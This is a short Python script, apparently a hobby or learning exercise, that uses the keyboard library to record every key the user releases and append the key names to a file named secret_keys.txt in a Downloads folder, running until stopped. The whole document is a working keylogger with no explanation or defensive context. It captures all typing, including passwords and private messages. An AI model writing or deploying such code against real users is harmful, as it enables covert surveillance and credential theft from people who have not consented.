import keyboard

out_file = open("C:\\Users\\hyani\\Downloads\\secret_keys.txt","w")

def new_key(event):
    button = event.name
    out_file.write(button)
    out_file.flush()

keyboard.on_release(callback=new_key)
keyboard.wait()
